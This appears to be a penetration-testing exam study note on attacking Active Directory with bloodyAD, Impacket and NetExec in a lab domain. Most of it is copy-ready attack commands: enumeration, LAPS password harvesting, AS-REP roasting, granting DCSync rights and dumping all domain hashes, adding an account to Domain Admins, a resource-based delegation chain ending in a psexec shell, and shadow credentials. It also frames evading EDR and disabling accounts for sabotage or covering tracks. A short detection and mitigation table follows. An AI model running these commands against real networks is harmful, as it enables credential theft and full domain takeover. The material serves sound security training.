# Bloody-AD=========COMMANDS
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ UTILS_HUB]]

---
tags:
  - cpts
  - penetration-testing
  - active-directory
  - bloodyAD
  - impacket
date: "2026-08-31"
status: complete
difficulty: intermediate
---

# Active Directory Exploitation with bloodyAD

> **🎯 Objective:** Master fileless, direct LDAP/RPC Active Directory enumeration and exploitation using `bloodyAD`, bypassing traditional PowerShell restrictions and EDR monitoring.

---

## 📋 Overview

`bloodyAD` is a modern, Python-based Active Directory exploitation tool. It interacts directly with LDAP and RPC protocols, making it highly effective in environments where PowerShell is heavily monitored or restricted (AMSI/Constrained Language Mode). It pairs seamlessly with `impacket` and `NetExec` (nxc) for a complete, fileless attack chain.

**Key Concepts:**
- **Fileless Execution:** Runs from an attacking machine or a Linux pivot, leaving minimal artifacts on the target.
- **Direct LDAP/RPC:** Bypasses PowerShell-based tooling (like PowerView) entirely.
- **ACL Abuse:** Directly manipulates Access Control Lists (GenericAll, ForceChangePassword, DCSync).
- **Delegation & Shadow Credentials:** Modern Kerberos abuse techniques (RBCD, KeyCredentialLink).

---

## 🗺️ Phase 1: Architecture & DNS Mapping

> [!info] **OU & Container Mapping**
> Enumerate the Active Directory structural architecture to evaluate Group Policy (GPO) boundary placements and hidden OUs.
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u administrator -p 'Ignite@987' get children --otype container
> bloodyAD --host 192.168.1.11 -d ignite.local -u administrator -p 'Ignite@987' get children --otype useronly
> ```

> [!info] **Network Zone DNS Dump**
> Extract internal active DNS records filelessly to map hidden endpoints, staging servers, and subnet bridges.
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u administrator -p 'Ignite@987' get dnsDump
> ```

---

## 👥 Phase 2: Privilege & Membership Analysis

> [!tip] **Individual Group Scoping**
> Inspect the structural security groups a target user account currently inherits or holds direct access to.
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u administrator -p 'Ignite@987' get membership raj
> ```

> [!tip] **High-Privilege Roster Dumping**
> Query the explicit `member` attributes of the Domain Admins group to isolate highly privileged accounts.
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u administrator -p 'Ignite@987' get object "Domain Admins" --attr member
> ```

> [!tip] **Deep LDAP Attribute Inspection**
> Dump all properties from a target user's schema data to catch cleartext backdoors, descriptions, or administrative tracking bits.
> ```bash
> bloodyAD -d ignite.local -u administrator -p Ignite@987 --host 192.168.1.11 get object aaru
> ```

---

## ⚙️ Phase 3: Account Management Attacks

> [!warning] **Account Disabling Control**
> Toggle User Account Control (UAC) flags to apply an administrative lock on an active user account (useful for sabotage or covering tracks).
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u Administrator -p 'Ignite@987' add uac tom -f ACCOUNTDISABLE
> ```

> [!warning] **Account Enabling Control**
> Strip away the restriction flag to cleanly restore or verify active authentication capabilities on a user account.
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u Administrator -p 'Ignite@987' remove uac tom -f ACCOUNTDISABLE
> ```

> [!tip] **Machine Account Quota (MAQ) Triage**
> Read the root domain descriptor property to check if standard users can spin up fresh computer objects (Required for RBCD).
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u Administrator -p 'Ignite@987' get object "DC=ignite,DC=local" --attr ms-DS-MachineAccountQuota
> ```

---

## 🏹 Phase 4: Kerberos-Based Attacks

> [!danger] **SPN Modification (Kerberoasting Setup)**
> Write a fake Service Principal Name to a target account to make it targetable via Kerberoasting engines.
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u Administrator -p 'Ignite@987' set object raj servicePrincipalName -v 'ignite/hackingarticles'
> ```

> [!danger] **Kerberoastable Account Hunting**
> Sweep the domain using LDAP search filters to locate all non-disabled accounts carrying custom SPN attributes.
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u administrator -p 'Ignite@987' get search --filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))' --attr sAMAccountName
> ```

> [!danger] **AS-REP Roasting Activation**
> Disable mandatory Kerberos pre-authentication flags on a user account to capture a crackable hash over the wire.
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u administrator -p Ignite@987 add uac yashika -f DONT_REQ_PREAUTH
> ```

> [!danger] **AS-REP Roasting Hash Extraction**
> Extract the crackable cipher suite ticket for accounts that do not require pre-authentication using Impacket.
> ```bash
> impacket-GetNPUsers ignite.local/yashika -dc-ip 192.168.1.11 -no-pass
> ```

---

## 🔨 Phase 5: User & Credential Manipulation

> [!info] **New User Creation**
> Provision a fresh user account directly inside the Active Directory database.
> ```bash
> bloodyAD -d ignite.local -u administrator -p Ignite@987 --host 192.168.1.11 add user kinjal Password@1
> ```

> [!info] **Object Profile Verification**
> Read back the newly initialized user object parameters via LDAP to ensure proper placement.
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u administrator -p Ignite@987 get object kinjal
> ```

> [!tip] **Expose LAPS Registry Passwords**
> Query LAPS attributes across computer records to harvest cleartext local administrator strings.
> ```bash
> bloodyAD --host "192.168.1.11" -d "ignite.local" -u "aarti" -p "Password@1" get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
> ```

> [!tip] **Mass Password/Description Scraping**
> Audit domain properties to find cleartext passwords mistakenly typed into description fields.
> ```bash
> bloodyAD -u raj -p 'Password@1' -d ignite.local --host 192.168.1.48 get search --filter '(|(userPassword=*)(description=*))' --attr userPassword,description
> ```

---

## 🔑 Phase 6: DCSync Attack Path

> [!danger] **Grant Replication Rights**
> Inject complete directory replication rights (`GetChanges` and `GetChangesAll`) onto a controlled user account.
> ```bash
> bloodyAD -d ignite.local -u administrator -p Ignite@987 --host 192.168.1.11 add dcsync kinjal
> ```

> [!danger] **Execute DCSync Hash Dump**
> Masquerade as a Domain Controller using Impacket to dump the domain's entire NT hash vault database.
> ```bash
> impacket-secretsdump ignite.local/kinjal:Password@1@192.168.1.11
> ```

> [!warning] **Revoke Replication Rights**
> Strip away the directory replication rights from the user account to return the domain to a clean state (OpSec cleanup).
> ```bash
> bloodyAD -d ignite.local -u administrator -p Ignite@987 --host 192.168.1.11 remove dcsync kinjal
> ```

---

## 🎭 Phase 7: AD ACL Abuse Techniques

> [!danger] **Abuse ForceChangePassword Rights**
> Forcibly overwrite an account's password string without needing to know or verify their current credential.
> ```bash
> bloodyAD -d ignite.local -u natasha -p Password@1 --host 192.168.1.11 set password hulk Ironman@123
> ```

> [!info] **Validate Password Reset via LDAP**
> Authenticate via NetExec to quickly verify the new password baseline.
> ```bash
> nxc ldap 192.168.1.11 -u hulk -p Ironman@123
> ```

> [!danger] **Grant GenericAll on Security Groups**
> Modify group access descriptors to grant an account full configuration control over a target security group.
> ```bash
> bloodyAD --host 192.168.1.11 -d ignite.local -u administrator -p Ignite@987 add genericAll "CN=Domain Admins,CN=Users,DC=ignite,DC=local" aaru
> ```

> [!danger] **Abuse GenericAll to Join Group**
> Leverage the newly assigned control permissions to inject an account straight into the Domain Admins group.
> ```bash
> bloodyAD --host "192.168.1.11" -d "ignite.local" -u "aaru" -p "Password@1" add groupMember "Domain Admins" "aaru"
> ```

---

## 🔀 Phase 8: Resource-Based Constrained Delegation (RBCD)

> [!danger] **Create Fake Computer Account**
> Abuse default domain privileges (MAQ) to register a new machine account to act as the delegation bridge head.
> ```bash
> bloodyAD -u geet -p 'Password@1' -d ignite.local --host 192.168.1.11 add computer fakecomp 'Password@123'
> ```

> [!danger] **Configure RBCD Impersonation Pathway**
> Write the fake computer's SID into the Domain Controller's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute.
> ```bash
> bloodyAD --host 192.168.1.11 -u geet -p 'Password@1' -d ignite.local add rbcd 'DC$' 'fakecomp$'
> ```

> [!danger] **Request Constrained Impersonation Ticket**
> Execute an S4U Kerberos ticket transaction to impersonate a Domain Administrator over the target DC service.
> ```bash
> impacket-getST ignite.local/'fakepc$':Password@123 -spn cifs/DC.ignite.local -impersonate administrator -dc-ip 192.168.1.11
> ```

> [!danger] **Pass-the-Ticket Command Shell**
> Export the recovered ccache service ticket payload to drop into an administrative command console.
> ```bash
> export KRB5CCNAME=administrator@cifs_dc.ignite.local@IGNITE.LOCAL.ccache
> impacket-psexec ignite.local/administrator@DC.ignite.local -k -no-pass -dc-ip 192.168.1.11
> ```

---

## 👤 Phase 9: Shadow Credentials Attack

> [!danger] **Register Public Key Mapping**
> Inject a fresh certificate configuration directly into a target computer's (or user's) `msDS-KeyCredentialLink` property, allowing you to authenticate as them via PKINIT.
> ```bash
> bloodyAD --host 192.168.1.11 -u sita -p Password@1 -d ignite.local add shadowCredentials DC$
> ```
> *(Note: Follow up with `impacket-getTGT` or `whisker` to request the TGT using the injected key).*

---

## 🗺️ Exam Mental Model

```text
Recon (bloodyAD get) → Identify Weak ACLs/MAQ → Manipulate Objects (add user/set SPN/add dcsync) → Execute Payload (impacket/nxc) → Cleanup (remove dcsync/remove uac)
```

> [!SUCCESS] bloodyAD Rule of Thumb
> Always pair `bloodyAD` modifications with immediate verification. If you `add dcsync`, immediately run `secretsdump`. If you `set password`, immediately verify with `nxc`. This confirms the LDAP write was successful before moving on.

---

## 🛡️ Defensive Perspective

| Attack / Weakness | Detection | Mitigation |
|---|---|---|
| **RBCD / Shadow Credentials** | Event ID 5136 (Directory Service Object Modified) on `msDS-AllowedToActOnBehalfOfOtherIdentity` or `msDS-KeyCredentialLink` | Reduce MAQ to 0; monitor for new computer account creation by non-admins |
| **DCSync Abuse** | Event ID 4662 (Object Access) with `GetChangesAll` rights; unusual replication traffic from non-DC IPs | Restrict `Replicating Directory Changes` to actual Domain Controllers only |
| **ACL Abuse (GenericAll)** | Event ID 5136 on critical groups (e.g., Domain Admins) | Implement Tiered Administration; alert on modifications to high-value group ACLs |
| **LAPS Extraction** | Unusual LDAP queries filtering for `ms-mcs-admpwd` | Restrict LAPS read access to specific helpdesk groups; monitor LDAP query patterns |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **bloodyAD** is your go-to when PowerShell is blocked or heavily monitored. It speaks native LDAP/RPC.
> 2. **MAQ (Machine Account Quota)** is the gateway to RBCD. Always check it (`ms-DS-MachineAccountQuota`).
> 3. **Cleanup is critical.** Always `remove dcsync` or revert UAC flags after a successful engagement to avoid burning the bridge or triggering alerts.

---

## 🔗 Related Topics

- [[Kerberos Delegation (RBCD & Unconstrained)]]
- [[Active Directory ACL Abuse]]
- [[Impacket Toolkit Usage]]
- [[Shadow Credentials & PKINIT]]

---

## 🧪 Practice

- [ ] Use `bloodyAD` to dump the `ms-DS-MachineAccountQuota` of a target domain.
- [ ] Create a new user via `bloodyAD`, grant them `dcsync` rights, and dump hashes with `impacket-secretsdump`.
- [ ] Perform a full RBCD chain: Create computer → Add RBCD → Get ST → Pass-the-Ticket with `psexec -k`.
- [ ] Clean up all created objects and revoked permissions after a successful lab completion.
```

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[🗂️ UTILS_HUB]]
